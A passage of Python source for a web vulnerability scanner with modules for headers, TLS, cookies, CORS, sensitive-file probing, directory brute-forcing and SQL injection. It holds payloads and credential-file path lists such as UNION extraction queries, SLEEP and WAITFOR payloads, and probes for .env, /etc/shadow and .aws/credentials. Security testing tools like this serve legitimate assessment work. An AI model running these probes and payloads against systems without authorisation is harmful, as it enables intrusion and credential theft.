    }
    try:
        r = rget(url)
        hdrs_lower = {k.lower(): v for k, v in r.headers.items()}
        missing = []
        for hdr, meta in REQUIRED.items():
            if hdr not in hdrs_lower:
                vuln(f"Missing: {hdr}", meta["sev"])
                add("headers", {"header": hdr, "severity": meta["sev"],
                    "title": meta["title"],
                    "description": meta["desc"],
                    "recommendation": meta["fix"]})
                missing.append(hdr)
            else:
                vlog(f"Present: {hdr}: {hdrs_lower[hdr][:80]}")
        # Check for Server header info disclosure
        if "server" in hdrs_lower:
            sv = hdrs_lower["server"]
            if any(c.isdigit() for c in sv):
                vuln(f"Server header reveals version: {sv}", "Low")
                add("headers", {"header": "server", "severity": "Low",
                    "title": "Server Header Reveals Version",
                    "description": f"The Server header discloses software version: '{sv}'. Attackers can use this to find specific CVEs.",
                    "recommendation": "Remove or genericize the Server header in web server configuration.\nNginx: add \"server_tokens off;\" in http{} or server{} block.\nApache: Set \"ServerTokens Prod\" and \"ServerSignature Off\" in httpd.conf."})
        # Check for X-Powered-By
        if "x-powered-by" in hdrs_lower:
            xpb = hdrs_lower["x-powered-by"]
            vuln(f"X-Powered-By reveals technology: {xpb}", "Low")
            add("headers", {"header": "x-powered-by", "severity": "Low",
                "title": "X-Powered-By Header Reveals Technology",
                "description": f"X-Powered-By: {xpb} discloses backend technology. Attackers use this to target version-specific exploits.",
                "recommendation": "Remove X-Powered-By header.\nPHP: set expose_php=Off in php.ini\nNode/Express: app.disable('x-powered-by') or use helmet()\nNginx: add_header X-Powered-By \"\";  (or simply omit it)\nApache: Header always unset X-Powered-By"})
        if not missing:
            good("All required security headers are present")
    except Exception as e:
        err(f"Headers check: {e}")
    _module_done("headers")

# ═══ MODULE 5 — HTTP METHODS ═════════════════════════════════════
def check_methods(url):
    if _module_skip("methods"): info("Skipping HTTP methods (already done)"); return
    section("MODULE 5 — HTTP METHODS","⚙")
    DANGEROUS = {"PUT","DELETE","TRACE","CONNECT","PATCH","PROPFIND","PROPPATCH",
                 "MKCOL","COPY","MOVE","LOCK","UNLOCK","SEARCH"}
    try:
        r = _sess.options(url, timeout=TIMEOUT, verify=False)
        allowed_hdr = r.headers.get("Allow","") + r.headers.get("Public","")
        methods = set(m.strip().upper() for m in allowed_hdr.split(",") if m.strip())
        if not methods:
            # Brute-force methods manually
            for m in ["GET","POST","PUT","DELETE","TRACE","CONNECT","PATCH","OPTIONS","HEAD"]:
                try:
                    tr = _sess.request(m, url, timeout=5, verify=False)
                    if tr.status_code not in (405, 501):
                        methods.add(m)
                except Exception:
                    pass
        for m in methods:
            if m in DANGEROUS:
                sev = "Critical" if m in ("PUT","DELETE","CONNECT") else "High" if m in ("TRACE","PROPFIND") else "Medium"
                vuln(f"Dangerous method allowed: {m}", sev)
                add("methods", {"method": m, "severity": sev,
                    "title": f"Dangerous HTTP Method Allowed: {m}",
                    "description": f"The {m} method is enabled. This can allow file upload, deletion, debug information, or proxy abuse.",
                    "recommendation": f"Disable {m} in your web server configuration unless absolutely required."})
            else:
                info(f"Method allowed: {m}")
    except Exception as e:
        err(f"HTTP methods check: {e}")
    _module_done("methods")

# ═══ MODULE 6 — TECHNOLOGY DETECTION ════════════════════════════
def detect_technology(url):
    if _module_skip("tech"): info("Skipping tech detection (already done)"); return
    section("MODULE 6 — TECHNOLOGY DETECTION","🔬")
    TECH_SIGS = {
        "WordPress":  ["/wp-content/","/wp-includes/","wp-login.php","WordPress"],
        "Drupal":     ["Drupal","drupal.js","drupal.min.js","X-Generator: Drupal"],
        "Joomla":     ["/components/com_","Joomla","joomla"],
        "Magento":    ["Mage.","mage/","magento","Magento"],
        "Laravel":    ["laravel","XSRF-TOKEN","laravel_session"],
        "Django":     ["csrfmiddlewaretoken","Django","djdt"],
        "Ruby on Rails":["_rails_session","X-Powered-By: Phusion Passenger","rails"],
        "ASP.NET":    ["ASP.NET","__VIEWSTATE","__EVENTVALIDATION","X-AspNet-Version"],
        "PHP":        ["X-Powered-By: PHP","PHPSESSID",".php"],
        "Node.js":    ["X-Powered-By: Express","connect.sid"],
        "Apache":     ["Apache","apache"],
        "Nginx":      ["nginx","Nginx"],
        "IIS":        ["IIS","Microsoft-IIS","ASP.NET"],
        "jQuery":     ["jquery","jQuery"],
        "React":      ["react","React","__REACT"],
        "Angular":    ["ng-version","angular","Angular"],
        "Vue.js":     ["__vue__","vue.js","Vue"],
        "Bootstrap":  ["bootstrap","Bootstrap"],
        "Cloudflare": ["cloudflare","cf-ray"],
        "Varnish":    ["X-Varnish","Via: 1.1 varnish"],
        "Tomcat":     ["Apache Tomcat","Coyote","JSESSIONID"],
    }
    try:
        r = rget(url)
        hdrs = str(r.headers).lower()
        body = r.text[:10000]
        body_lower = body.lower()
        detected = []
        for tech, sigs in TECH_SIGS.items():
            if any(s.lower() in hdrs or s.lower() in body_lower for s in sigs):
                detected.append(tech)
        if detected:
            good(f"Technologies detected: {', '.join(detected)}")
            for t in detected:
                info(f"  → {t}")
                add("tech", {"technology": t, "severity": "Info",
                    "title": f"Technology Detected: {t}",
                    "description": f"The application appears to use {t}. If the version is identifiable, attackers can search for version-specific CVEs.",
                    "recommendation": f"Keep {t} updated. Remove version disclosure from headers and HTML comments."})
        else:
            info("No specific technologies identified from signatures")
    except Exception as e:
        err(f"Tech detection: {e}")
    _module_done("tech")

# ═══ MODULE 7 — SSL/TLS CHECK (v9.0: TLS1.0/1.1 + weak cipher detection) ═
def check_ssl(url):
    if _module_skip("ssl"): info("Skipping SSL/TLS (already done)"); return
    section("MODULE 7 — SSL/TLS ANALYSIS","🔐")
    parsed = urlparse(url)
    host = parsed.hostname
    port = parsed.port or (443 if parsed.scheme == "https" else 80)

    if parsed.scheme != "https":
        vuln("Site does not use HTTPS — all traffic is plaintext", "High")
        add("ssl", {"severity": "High",
            "title": "No HTTPS / Plaintext HTTP",
            "description": "The target uses HTTP without encryption. All data including credentials are transmitted in plaintext and visible to network attackers.",
            "recommendation": "Obtain an SSL/TLS certificate (free from Let's Encrypt) and redirect all HTTP to HTTPS."})
        _module_done("ssl"); return

    # Check certificate
    try:
        ctx = ssl.create_default_context()
        with ctx.wrap_socket(socket.socket(), server_hostname=host) as s:
            s.settimeout(10)
            s.connect((host, port))
            cert = s.getpeercert()
            cipher = s.cipher()
            proto = s.version()
            vlog(f"Protocol: {proto}  Cipher: {cipher}")

        # Certificate expiry
        exp_str = cert.get("notAfter","")
        if exp_str:
            try:
                exp = datetime.datetime.strptime(exp_str, "%b %d %H:%M:%S %Y %Z")
                days_left = (exp - datetime.datetime.utcnow()).days
                if days_left < 0:
                    vuln(f"SSL certificate EXPIRED {abs(days_left)} days ago!", "Critical")
                    add("ssl", {"severity": "Critical",
                        "title": "SSL Certificate Expired",
                        "description": f"The SSL certificate expired {abs(days_left)} days ago. Browsers will show a security warning and users cannot connect securely.",
                        "recommendation": "Renew the certificate immediately. Use Let's Encrypt for free auto-renewing certificates."})
                elif days_left < 14:
                    vuln(f"SSL certificate expires in {days_left} days (URGENT)", "High")
                    add("ssl", {"severity": "High",
                        "title": f"SSL Certificate Expires in {days_left} Days",
                        "description": f"The SSL certificate will expire in {days_left} days.",
                        "recommendation": "Renew the certificate immediately to avoid disruption."})
                elif days_left < 30:
                    warn(f"SSL certificate expires in {days_left} days")
                    add("ssl", {"severity": "Medium",
                        "title": f"SSL Certificate Expires Soon ({days_left} days)",
                        "description": f"Certificate expires in {days_left} days.",
                        "recommendation": "Schedule certificate renewal within the next two weeks."})
                else:
                    good(f"Certificate valid for {days_left} more days (expires: {exp_str})")
            except ValueError:
                warn(f"Could not parse cert expiry: {exp_str}")

        # Subject CN
        subj = dict(x[0] for x in cert.get("subject", []))
        cn = subj.get("commonName", "")
        info(f"Certificate CN: {cn}")
        if cn and host not in cn and not cn.startswith("*"):
            vuln(f"Certificate CN mismatch: {cn} vs host: {host}", "High")
            add("ssl", {"severity": "High",
                "title": "SSL Certificate CN Mismatch",
                "description": f"Certificate CN '{cn}' does not match host '{host}'.",
                "recommendation": "Obtain a certificate issued for the correct domain name."})

        # Protocol version check (v9.0)
        if proto in ("TLSv1", "TLSv1.0"):
            vuln(f"TLS 1.0 in use — deprecated and vulnerable (BEAST, POODLE)", "High")
            add("ssl", {"severity": "High",
                "title": "TLS 1.0 Deprecated Protocol In Use",
                "description": "TLS 1.0 is deprecated (RFC 8996) and vulnerable to BEAST and POODLE attacks. PCI DSS compliance requires disabling TLS 1.0.",
                "recommendation": "Disable TLS 1.0 and 1.1. Enable TLS 1.2 and TLS 1.3 only.\nNginx: ssl_protocols TLSv1.2 TLSv1.3;\nApache: SSLProtocol all -SSLv3 -TLSv1 -TLSv1.1\nTest: openssl s_client -connect target.com:443 -tls1 (should fail)"})
        elif proto in ("TLSv1.1",):
            vuln(f"TLS 1.1 in use — deprecated", "Medium")
            add("ssl", {"severity": "Medium",
                "title": "TLS 1.1 Deprecated Protocol In Use",
                "description": "TLS 1.1 is deprecated (RFC 8996). While less vulnerable than TLS 1.0, it should be disabled in favour of TLS 1.2/1.3.",
                "recommendation": "Disable TLS 1.1. Configure server to use TLS 1.2 and TLS 1.3."})
        elif proto in ("TLSv1.2", "TLSv1.3"):
            good(f"Protocol: {proto} (acceptable)")

        # Weak cipher detection (v9.0)
        if cipher:
            cipher_name = cipher[0] if isinstance(cipher, tuple) else str(cipher)
            weak_ciphers = ["RC4","DES","3DES","MD5","NULL","EXPORT","anon","ADH","AECDH","RC2"]
            if any(w.lower() in cipher_name.lower() for w in weak_ciphers):
                vuln(f"Weak cipher in use: {cipher_name}", "High")
                add("ssl", {"severity": "High",
                    "title": f"Weak Cipher Suite: {cipher_name}",
                    "description": f"The negotiated cipher suite '{cipher_name}' is considered weak and may be vulnerable to cryptographic attacks.",
                    "recommendation": "Configure server to use only strong cipher suites.\nNginx: ssl_ciphers ECDHE-ECDSA-AES128-GCM-SHA256:ECDHE-RSA-AES128-GCM-SHA256:ECDHE-ECDSA-AES256-GCM-SHA384:ECDHE-RSA-AES256-GCM-SHA384:ECDHE-ECDSA-CHACHA20-POLY1305:ECDHE-RSA-CHACHA20-POLY1305;\nssl_prefer_server_ciphers off;\nApache: SSLCipherSuite ECDHE-ECDSA-AES128-GCM-SHA256:ECDHE-RSA-AES128-GCM-SHA256:ECDHE-ECDSA-AES256-GCM-SHA384:ECDHE-RSA-AES256-GCM-SHA384\nDisable: RC4, DES, 3DES, MD5-based, EXPORT ciphers."})
            else:
                good(f"Cipher: {cipher_name} (acceptable)")

    except ssl.SSLError as e:
        vuln(f"SSL error: {e}", "High")
        add("ssl", {"severity": "High",
            "title": "SSL/TLS Error",
            "description": f"SSL handshake failed: {e}",
            "recommendation": "Review server SSL configuration. Ensure a valid certificate is installed."})
    except Exception as e:
        err(f"SSL check: {e}")

    # Check if HTTP also accessible (mixed scheme)
    http_url = url.replace("https://", "http://", 1)
    try:
        r = rget(http_url, allow_redirects=False, timeout=5)
        if r.status_code not in (301, 302, 307, 308):
            vuln("HTTP accessible without redirect to HTTPS", "Medium")
            add("ssl", {"severity": "Medium",
                "title": "HTTP Not Redirected to HTTPS",
                "description": "The site is accessible via plain HTTP without being redirected to HTTPS. Users who type the URL without 'https://' will use an insecure connection.",
                "recommendation": "Add a 301 redirect from all HTTP to HTTPS.\nNginx:\n  server { listen 80; server_name _; return 301 https://$host$request_uri; }\nApache: Redirect permanent / https://yourdomain.com/  (or use RewriteRule)\nThen add HSTS: Nginx: add_header Strict-Transport-Security \"max-age=31536000; includeSubDomains\" always;\nApache: Header always set Strict-Transport-Security \"max-age=31536000; includeSubDomains\""})
        else:
            good("HTTP properly redirects to HTTPS")
    except Exception:
        pass
    _module_done("ssl")

# ═══ MODULE 8 — COOKIE SECURITY ══════════════════════════════════
def check_cookies(url):
    if _module_skip("cookies"): info("Skipping cookies (already done)"); return
    section("MODULE 8 — COOKIE SECURITY","🍪")
    try:
        r = rget(url)
        cookies = r.cookies
        if not cookies:
            info("No cookies set by server")
            _module_done("cookies"); return
        for c in cookies:
            issues = []
            if not c.secure:
                issues.append(("Secure flag missing", "Medium",
                    "Cookie can be transmitted over unencrypted HTTP connections, making it vulnerable to interception."))
            if not c.has_nonstandard_attr("HttpOnly"):
                issues.append(("HttpOnly flag missing", "Medium",
                    "Cookie is accessible via JavaScript, making it vulnerable to XSS-based session hijacking."))
            samesite = c.has_nonstandard_attr("SameSite") or c.has_nonstandard_attr("samesite")
            if not samesite:
                issues.append(("SameSite attribute missing", "Low",
                    "Without SameSite, the cookie may be sent with cross-site requests, enabling CSRF attacks."))
            if issues:
                for issue_title, sev, desc in issues:
                    vuln(f"Cookie '{c.name}': {issue_title}", sev)
                    add("cookies", {"cookie": c.name, "severity": sev,
                        "title": f"Cookie '{c.name}': {issue_title}",
                        "description": desc,
                        "recommendation": f"Set the {issue_title.split()[0]} attribute on cookie '{c.name}'."})
            else:
                good(f"Cookie '{c.name}': all security flags set")
    except Exception as e:
        err(f"Cookie check: {e}")
    _module_done("cookies")

# ═══ MODULE 9 — CORS CHECK (v9.0: null origin, subdomain wildcard, pre-flight) ═
def check_cors(url):
    if _module_skip("cors"): info("Skipping CORS (already done)"); return
    section("MODULE 9 — CORS MISCONFIGURATION","🌍")
    parsed = urlparse(url)
    base_domain = parsed.netloc

    test_origins = [
        "https://evil.com",
        "https://attacker.com",
        "null",                                              # v9.0: null origin
        f"https://evil.{base_domain}",                      # v9.0: subdomain of target
        f"https://{base_domain}.attacker.com",              # v9.0: target as prefix
        "https://www.google.com",
    ]

    found_issues = False
    for origin in test_origins:
        try:
            r = rget(url, headers={"Origin": origin})
            acao = r.headers.get("Access-Control-Allow-Origin","")
            acac = r.headers.get("Access-Control-Allow-Credentials","")

            if acao == "*" and acac.lower() == "true":
                vuln(f"CORS: wildcard + credentials — critical misconfiguration", "Critical")
                add("cors", {"origin_tested": origin, "severity": "Critical",
                    "title": "CORS: Wildcard Origin With Credentials",
                    "description": "The server returns Access-Control-Allow-Origin: * with Access-Control-Allow-Credentials: true. This allows any website to make authenticated requests on behalf of the user.",
                    "recommendation": "Never use Access-Control-Allow-Origin: * with credentials.\nNginx fix: map $http_origin $cors_origin { default \"\"; \"https://trusted.com\" $http_origin; }\n          add_header Access-Control-Allow-Origin $cors_origin always;\nApache fix: SetEnvIf Origin \"^https://trusted\\.com$\" CORS_ALLOW=1\n           Header always set Access-Control-Allow-Origin \"https://trusted.com\" env=CORS_ALLOW"})
                found_issues = True
            elif acao == origin or acao == "*":
                sev = "High" if acac.lower() == "true" else "Medium"
                vuln(f"CORS reflects origin '{origin[:40]}' (Credentials: {acac})", sev)
                add("cors", {"origin_tested": origin, "severity": sev,
                    "title": f"CORS Origin Reflected: {origin[:60]}",
                    "description": f"Server reflects the Origin header value '{origin}' in ACAO without validation. {'With credentials=true, this allows cross-origin authenticated requests.' if acac.lower()=='true' else 'Sensitive data may be accessible cross-origin.'}",
                    "recommendation": "Validate Origin header server-side before reflecting it.\nNever reflect request Origin blindly — check against an allowed list first.\nExample whitelist check (Nginx map block):\nmap $http_origin $allowed_origin {\n  default \"\";\n  \"https://app.example.com\" $http_origin;\n  \"https://admin.example.com\" $http_origin; }\nadd_header Access-Control-Allow-Origin $allowed_origin always;"})
                found_issues = True
        except Exception:
            pass

    # v9.0: Pre-flight CORS test
    try:
        pf_resp = _sess.options(url, timeout=TIMEOUT, verify=False, headers={
            "Origin": "https://evil.com",
            "Access-Control-Request-Method": "POST",
            "Access-Control-Request-Headers": "content-type,authorization"
        })
        acam = pf_resp.headers.get("Access-Control-Allow-Methods","")
        acah = pf_resp.headers.get("Access-Control-Allow-Headers","")
        if acam and "authorization" in acah.lower():
            vuln(f"CORS pre-flight allows cross-origin Authorization header", "High")
            add("cors", {"origin_tested": "pre-flight", "severity": "High",
                "title": "CORS Pre-flight Allows Authorization Header Cross-Origin",
                "description": f"Pre-flight response allows Methods: {acam}, Headers: {acah}. Allowing 'authorization' header cross-origin enables credential theft.",
                "recommendation": "Restrict allowed headers in CORS pre-flight to only those necessary. Never allow 'authorization' from untrusted origins."})
            found_issues = True
    except Exception:
        pass

    if not found_issues:
        good("No CORS misconfiguration detected")
    _module_done("cors")

# ═══ MODULE 10 — SENSITIVE FILES (v9.0: 150+ paths + keyword detection) ═
SENSITIVE_PATHS = [
    # Git/Version control
    "/.git/HEAD", "/.git/config", "/.git/COMMIT_EDITMSG", "/.git/index",
    "/.git/logs/HEAD", "/.gitignore", "/.gitmodules", "/.svn/entries",
    "/.svn/wc.db", "/.hg/hgrc",
    # Environment / Config
    "/.env", "/.env.local", "/.env.production", "/.env.development",
    "/.env.backup", "/.env.example", "/.env.old", "/.env.staging",
    "/config.php", "/config.php.bak", "/config.php.old", "/config.inc.php",
    "/configuration.php", "/config.yml", "/config.yaml", "/config.json",
    "/app/config/database.yml", "/config/database.yml",
    "/config/secrets.yml", "/config/credentials.yml",
    "/settings.py", "/local_settings.py", "/app_settings.py",
    "/web.config", "/web.config.bak", "/app.config",
    # Backup files
    "/backup.sql", "/backup.zip", "/backup.tar.gz", "/backup.tar",
    "/database.sql", "/db.sql", "/dump.sql", "/mysql.sql",
    "/site.tar.gz", "/www.tar.gz", "/htdocs.zip", "/html.zip",
    "/backup/", "/backups/", "/bak/", "/old/",
    # Admin / CMS
    "/admin/", "/admin/login", "/admin/index.php", "/administrator/",
    "/wp-admin/", "/wp-login.php", "/wp-config.php", "/wp-config.php.bak",
    "/wordpress/wp-config.php", "/cms/", "/panel/", "/cpanel/",
    "/phpmyadmin/", "/pma/", "/mysql/", "/adminer/", "/adminer.php",
    # Logs
    "/error.log", "/error_log", "/access.log", "/access_log",
    "/logs/error.log", "/logs/access.log", "/var/log/apache2/error.log",
    "/debug.log", "/laravel.log", "/storage/logs/laravel.log",
    "/app/storage/logs/laravel.log", "/log/", "/logs/",
    # System files (accessible via web)
    "/etc/passwd", "/etc/shadow", "/etc/hosts",
    "/proc/self/environ", "/proc/version",
    # API Keys / Credentials
    "/api/", "/api/v1/", "/api/v2/", "/api/swagger.json",
    "/swagger.json", "/swagger.yaml", "/openapi.json", "/openapi.yaml",
    "/api-docs", "/api-docs.json", "/graphql",
    # Docker / Cloud
    "/.dockerenv", "/docker-compose.yml", "/docker-compose.yaml",
    "/Dockerfile", "/.aws/credentials", "/.aws/config",
    "/secrets/", "/secret/", "/credentials/",
    # Node.js
    "/package.json", "/package-lock.json", "/yarn.lock",
    "/node_modules/.package-lock.json", "/.npmrc",
    # Ruby
    "/Gemfile", "/Gemfile.lock", "/.bundle/config",
    # Python
    "/requirements.txt", "/Pipfile", "/Pipfile.lock",
    "/setup.py", "/setup.cfg", "/.python-version",
    # PHP specific
    "/info.php", "/phpinfo.php", "/test.php", "/php.ini",
    "/composer.json", "/composer.lock",
    # CI/CD
    "/.travis.yml", "/.circleci/config.yml", "/.github/workflows/",
    "/Jenkinsfile", "/.gitlab-ci.yml", "/.bitbucket-pipelines.yml",
    # Misc sensitive
    "/robots.txt", "/sitemap.xml", "/.htaccess", "/.htpasswd",
    "/crossdomain.xml", "/clientaccesspolicy.xml",
    "/security.txt", "/.well-known/security.txt",
    "/CHANGELOG", "/CHANGELOG.md", "/CHANGELOG.txt",
    "/README", "/README.md", "/VERSION", "/INSTALL",
    "/server-status", "/server-info", "/.DS_Store",
    "/thumbs.db", "/desktop.ini",
    # Tomcat / Java
    "/manager/html", "/host-manager/html", "/web-inf/web.xml",
    "/WEB-INF/web.xml", "/META-INF/MANIFEST.MF",
    # IIS
    "/iisstart.htm", "/iis-85.png",
    # Jenkins
    "/jenkins/", "/job/", "/script",
    # Spring Boot
    "/actuator", "/actuator/health", "/actuator/env",
    "/actuator/mappings", "/actuator/beans", "/actuator/info",
    "/actuator/metrics", "/actuator/logfile", "/actuator/dump",
    # Kubernetes
    "/metrics", "/healthz", "/readyz", "/livez",
]

# Keywords that indicate sensitive content in a 200 response
SENSITIVE_KEYWORDS = [
    "password","passwd","secret","token","api_key","apikey","auth_token",
    "private_key","aws_access_key","aws_secret","database_url","db_password",
    "db_host","connection_string","credentials","BEGIN RSA PRIVATE KEY",
    "BEGIN OPENSSH PRIVATE KEY","-----BEGIN","DB_PASS","DB_USER","MYSQL_ROOT_PASSWORD",
    "SECRET_KEY","DJANGO_SECRET","JWT_SECRET","APP_KEY","ENCRYPTION_KEY",
]

def check_sensitive(url):
    if _module_skip("sensitive"): info("Skipping sensitive files (already done)"); return
    section("MODULE 10 — SENSITIVE FILES & DIRECTORIES","📁")
    info(f"Checking {len(SENSITIVE_PATHS)} sensitive paths (v9.0: keyword body detection)...")
    base = url.rstrip("/")
    found_count = 0

    def _check_path(path):
        target = base + path
        try:
            r = rget(target, allow_redirects=False, timeout=TIMEOUT)
            if r.status_code in (200, 206):
                size = len(r.content)
                if size < 10: return None  # Skip empty responses
                # Keyword detection in body
                body_low = r.text[:5000].lower()
                found_kw = [kw for kw in SENSITIVE_KEYWORDS if kw.lower() in body_low]
                return (path, r.status_code, size, found_kw)
            elif r.status_code in (301, 302):
                # Directory redirect — worth noting
                if path.endswith("/"):
                    return (path, r.status_code, 0, [])
        except Exception:
            pass
        return None

    total = len(SENSITIVE_PATHS); done = 0
    with ThreadPoolExecutor(max_workers=20) as ex:
        futs = {ex.submit(_check_path, p): p for p in SENSITIVE_PATHS}
        for f in as_completed(futs):
            done += 1; progress(done, total, futs[f])
            res = f.result()
            if res:
                path, status, size, kws = res
                sev = "Critical" if kws else ("High" if any(x in path for x in [
                    ".env","config","passwd","shadow","credentials",".git","wp-config",
                    "actuator/env","actuator/dump","actuator/logfile"]) else "Medium")
                # Files that are meant to be public are only Info when they hold no secrets.
                _benign = path.lstrip("/").lower() in (
                    "robots.txt","sitemap.xml","sitemap.xml.gz","security.txt",
                    ".well-known/security.txt","humans.txt","favicon.ico",
                    "crossdomain.xml","clientaccesspolicy.xml","manifest.json",
                    "browserconfig.xml","ads.txt","app-ads.txt")
                if _benign and not kws:
                    sev = "Info"
                kw_note = f" ⚠ SECRETS FOUND: {', '.join(kws[:5])}" if kws else ""
                if sev in ("Critical", "High"):
                    vuln(f"[{status}] {path} ({size}B){kw_note}", sev)
                else:
                    info(f"[{status}] {path} ({size}B){kw_note}")
                add("sensitive", {"path": path, "status": status, "size": size,
                    "keywords_found": kws, "severity": sev,
                    "title": f"Sensitive File Accessible: {path}",
                    "description": f"HTTP {status} response for {path} ({size} bytes).{(' Contains sensitive keywords: ' + ', '.join(kws[:5])) if kws else ''}",
                    "recommendation": "Remove or restrict access to this file. Add 'deny from all' in .htaccess or equivalent in nginx/Apache config."})
                found_count += 1
    sys.stdout.write("\n")
    if found_count == 0:
        good("No accessible sensitive files found")
    else:
        warn(f"Found {found_count} accessible sensitive file(s)")
    _module_done("sensitive")

# ═══ MODULE 11 — DIRECTORY BRUTEFORCE (v9.0: extension fuzzing) ════
def dir_bruteforce(url, wordlist=None):
    if _module_skip("dirs"): info("Skipping directory brute-force (already done)"); return []
    section("MODULE 11 — DIRECTORY BRUTEFORCE","📂")

    # v9.0: Extension fuzzing list
    EXTENSIONS = ["", ".php", ".bak", ".old", ".txt", ".zip", ".tar.gz",
                  ".sql", ".log", ".conf", ".cfg", ".xml", ".json", ".asp", ".aspx"]

    words = []
    if wordlist and os.path.exists(wordlist):
        try:
            with open(wordlist) as f:
                words = [l.strip() for l in f if l.strip()]
        except Exception: pass

    if not words:
        words = [
            "admin","login","dashboard","panel","api","backup","config","test",
            "dev","staging","static","assets","images","uploads","files","media",
            "includes","css","js","lib","vendor","src","app","wp-admin","phpmyadmin",
            "mysql","database","db","sql","logs","log","tmp","temp","cache",
            "docs","documentation","help","support","about","contact","home",
            "index","default","main","portal","user","users","register","signup",
            "forgot","reset","account","profile","settings","preferences",
            "search","sitemap","robots","cgi-bin","cgi","scripts","bin",
            "tools","utilities","components","modules","plugins","themes",
            "setup","install","update","upgrade","migration","deploy",
        ]

    base = url.rstrip("/")
    found = []
    info(f"Fuzzing {len(words)} words × {len(EXTENSIONS)} extensions = {len(words)*len(EXTENSIONS)} probes...")

    # ── Baseline: detect "soft 404" servers that return 200 for all URLs ──
    _baseline_size = None
    _baseline_body = None
    _soft404 = False
    try:
        import random, string
        _rand = "".join(random.choices(string.ascii_lowercase, k=16))
        _br = rget(f"{base}/{_rand}_does_not_exist", allow_redirects=False, timeout=6)
        if _br.status_code == 200:
            _soft404 = True
            _baseline_size = len(_br.content)
            _baseline_body = _br.text[:300].lower()
            info(f"[!] Soft-404 detected — server returns 200 for missing URLs (baseline {_baseline_size}B). Enabling content comparison.")
    except Exception:
        pass

    def _is_false_positive(r, ext=""):
        """Return True if response looks like a soft-404 homepage redirect."""
        body_low = r.text[:500].lower()
        sensitive = any(x in r.text.lower() for x in [
            "password", "passwd", "secret", "token", "api_key", "apikey",
            "db_pass", "database", "private_key", "aws_secret", "insert into",
            "create table", "mysql_", "pg_", "[database]", "sqlstate"
        ])
        # HTML response for a binary/backup extension → always false positive
        _is_html = "<!doctype" in body_low or "<html" in body_low
        if _is_html and not sensitive:
            return True
        # Soft-404 size match
        if _soft404 and _baseline_size:
            size_diff = abs(len(r.content) - _baseline_size)
            if size_diff < 200:
                return True
        return False

    def _check(word, ext):
        target = f"{base}/{word}{ext}"
        try:
            r = rget(target, allow_redirects=False, timeout=6)
            if r.status_code in (200, 204, 301, 302, 403):
                if r.status_code == 200 and _is_false_positive(r, ext):
                    return None   # soft-404 false positive — skip
                return (target, r.status_code, len(r.content), word, ext)
        except Exception:
            pass
        return None

    total = len(words) * len(EXTENSIONS); done = 0
    with ThreadPoolExecutor(max_workers=25) as ex:
        futs = {ex.submit(_check, w, e): (w, e) for w in words for e in EXTENSIONS}
        for f in as_completed(futs):
            done += 1
            if done % 50 == 0: progress(done, total, futs[f][0])
            res = f.result()
            if res:
                target, code, size, word, ext = res
                sev = "High" if code == 200 else ("Medium" if code == 403 else "Low")
                # Bump severity for backup extensions
                if ext in (".bak",".old",".sql",".zip",".tar.gz",".log",".conf") and code == 200:
                    sev = "Critical"
                # Files meant to be public are Info, not High, when reachable.
                if (word + ext).lstrip("/").lower() in (
                        "robots.txt","sitemap.xml","favicon.ico","security.txt",
                        "humans.txt","crossdomain.xml","clientaccesspolicy.xml",
                        "manifest.json","browserconfig.xml","ads.txt"):
                    sev = "Info"
                note = f"[{code}] {target} ({size}B)"
                if sev in ("Critical","High"): vuln(note, sev)
                else: info(note)
                item = {"url": target, "status": code, "size": size,
                        "extension": ext, "severity": sev,
                        "title": f"Directory/File Found: {word}{ext} [{code}]",
                        "description": f"HTTP {code} at {target} ({size} bytes). {'Backup file accessible — may contain credentials or source code.' if ext in ('.bak','.old','.sql') else ''}",
                        "recommendation": "Review access controls. Remove backup files from web root. Return 404 instead of 403 for sensitive paths."}
                found.append(item)
                add("dirs", item)
    sys.stdout.write("\n")
    good(f"Found {len(found)} path(s)") if found else info("No directories/files found")
    _module_done("dirs")
    return found

# ═══ MODULE 12 — SQL INJECTION (parallel payload testing) ════════
def sqli_scan(url):
    if _module_skip("sqli"): info("Skipping SQLi (already done)"); return
    section("MODULE 12 — SQL INJECTION","💉")

    # v12.0: Extended DB error signatures for more reliable detection
    DB_ERRORS = {
        "MySQL":      ["you have an error in your sql syntax","mysql_fetch","mysql_num_rows",
                       "warning: mysql","1064 you have","supplied argument is not",
                       "mysql_query()","mysql_result()","column count doesn't match",
                       "unknown column","table 'mysql","access denied for user"],
        "PostgreSQL": ["pg_query()","pg_exec()","syntax error at or near",
                       "unterminated quoted string","pg_fetch_assoc","pg_connect()",
                       "pgsql error","postgresql query failed","pg_num_rows",
                       "invalid input syntax for","relation \"","column \""],
        "MSSQL":      ["microsoft sql server","odbc sql server","unclosed quotation mark",
                       "incorrect syntax near","conversion failed","sql server driver",
                       "mssqlclient","oledb provider for sql","[microsoft][odbc]",
                       "sqlexception","procedure or function","expects parameter"],
        "Oracle":     ["ora-01756","ora-00907","ora-00933","oracle error",
                       "quoted string not properly terminated","ora-00942",
                       "ora-01400","ora-00001","oracle database error","oci_"],
        "SQLite":     ["sqlite_","sqlite3_","sql logic error","unrecognized token",
                       "sqliteexception","unable to open database file"],
        "Generic":    ["sql error","database error","query failed","sql syntax",
                       "db query","syntax error","invalid query","database query",
                       "sql command","odbc error","data source error"],
    }

    # v12.0: Payloads — error-based, UNION column count, data extraction, time-based, POST
    SQLI_PAYLOADS = [
        # Basic error-based
        ("'",                                       "error"),
        ("\"",                                      "error"),
        ("\\",                                      "error"),
        ("' OR '1'='1'--",                          "error"),
        ("' OR 1=1--",                              "error"),
        ("') OR ('1'='1",                           "error"),
        # ORDER BY column count enumeration (triggers error when N > actual columns)
        ("' ORDER BY 1--",                          "error"),
        ("' ORDER BY 5--",                          "error"),
        ("' ORDER BY 10--",                         "error"),
        ("' ORDER BY 50--",                         "error"),
        ("1 ORDER BY 100--",                        "error"),
        # UNION-based data extraction (MySQL, MSSQL, PostgreSQL)
        ("' UNION SELECT NULL--",                   "error"),
        ("' UNION SELECT NULL,NULL--",              "error"),
        ("' UNION SELECT NULL,NULL,NULL--",         "error"),
        ("' UNION SELECT @@version,NULL--",         "union"),
        ("' UNION SELECT @@version,NULL,NULL--",    "union"),
        ("' UNION SELECT version(),NULL--",         "union"),
        ("' UNION SELECT user(),NULL--",            "union"),
        ("' UNION SELECT database(),NULL--",        "union"),
        ("' UNION SELECT table_name,NULL FROM information_schema.tables LIMIT 1--", "union"),
        # NoSQL injection
        ('{"$gt":""}',                              "error"),
        ('{"$ne":null}',                            "error"),
        # Time-based blind (MySQL, MSSQL)
        ("'; SELECT SLEEP(3)--",                    "time"),
        ("'; WAITFOR DELAY '0:0:3'--",              "time"),
        ("' AND SLEEP(3)--",                        "time"),
